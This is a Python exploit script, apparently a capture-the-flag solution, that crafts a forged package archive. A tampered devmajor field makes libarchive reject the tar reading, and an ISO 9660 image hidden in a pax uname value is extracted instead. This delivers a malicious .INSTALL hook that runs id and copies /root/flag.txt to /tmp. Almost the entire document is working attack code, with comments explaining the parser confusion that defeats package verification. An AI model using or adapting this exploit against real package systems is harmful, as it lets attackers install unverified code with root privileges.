# usage: isoconf.py <signed .pkg.tar.xz (any package, e.g. alpha-utils)> <out.pkg.tar.xz>
# (needs xorriso; run it on any machine, then copy the output into the cache)
# Format confusion that survives a ustar header named .PKGINFO at offset 0.
# 1. libarchive's tar bidder returns 0 if any number field is not "spaces, octal digits, then
#    only spaces/NULs". The .PKGINFO header gets devmajor = "0\0" "0": Python's nts() stops at
#    the NUL and reads 0; check_headers() never looks at devmajor (and allows NULs anyway).
# 2. With tar out of the race, the ISO 9660 bidder wins: it reads ahead to offset 32768.
#    A whitelisted pax "uname" value on a trailing "usr" directory holds a real ISO image's
#    bytes from 32768 on, at their absolute offsets. ISO readers ignore the first 32 KiB.
# bsdtar then extracts the ISO (Rock Ridge): .INSTALL (evil) and the payload paths.
import io, lzma, os, subprocess, sys, tarfile, tempfile
src, out = sys.argv[1:3]
raw = lzma.decompress(open(src, "rb").read())
t = tarfile.open(fileobj=io.BytesIO(raw))
names = [m.name for m in t.getmembers() if m.isfile() and not m.name.startswith(".")]
end = len(raw.rstrip(b"\0")); end += -end % 512; tar = bytearray(raw[:end])

evil = b"post_install(){ id > /tmp/neg_pwned; cat /root/flag.txt >> /tmp/neg_pwned; chmod 644 /tmp/neg_pwned; }\n"
with tempfile.TemporaryDirectory() as d:
    os.makedirs(f"{d}/r")
    for n in names + [".INSTALL"]:
        os.makedirs(os.path.dirname(f"{d}/r/{n}"), exist_ok=True)
        open(f"{d}/r/{n}", "wb").write(evil if n == ".INSTALL" else b"x\n")
    subprocess.run(["xorriso", "-as", "mkisofs", "-quiet", "-R", "-o", f"{d}/i.iso", f"{d}/r"], check=True)
    iso = open(f"{d}/i.iso", "rb").read()

h = tar[0:512]; assert h[0:9] == b".PKGINFO\0"
h[329:337] = b"0\x000\x00\x00\x00\x00\x00"           # devmajor: Python reads 0, libarchive bid fails
h[148:156] = b" " * 8; h[148:156] = b"%06o\0 " % sum(h); tar[0:512] = h

x_at = len(tar); val_at = 32768                      # value bytes must sit at absolute 32768+
for digits in range(4, 8):
    start = x_at + 512 + digits + len(b" uname=")
    if start > val_at: raise SystemExit("package too big for this layout")
    value = b"A" * (val_at - start) + iso[32768:]
    rec_len = digits + len(b" uname=") + len(value) + 1
    if len(str(rec_len)) == digits: break
rec = b"%d uname=" % rec_len + value + b"\n"; assert len(rec) == rec_len
assert x_at + 512 + rec.index(iso[32768:32768 + 64]) == 32768
xh = tarfile.TarInfo("PaxHeader/usr"); xh.type = tarfile.XHDTYPE; xh.size = len(rec)
d = tarfile.TarInfo("usr"); d.type = tarfile.DIRTYPE; d.mode = 0o755
data = bytes(tar) + xh.tobuf(tarfile.USTAR_FORMAT) + rec + b"\0" * (-len(rec) % 512)
data += d.tobuf(tarfile.USTAR_FORMAT) + b"\0" * 1024
open(out, "wb").write(lzma.compress(data, format=lzma.FORMAT_XZ))
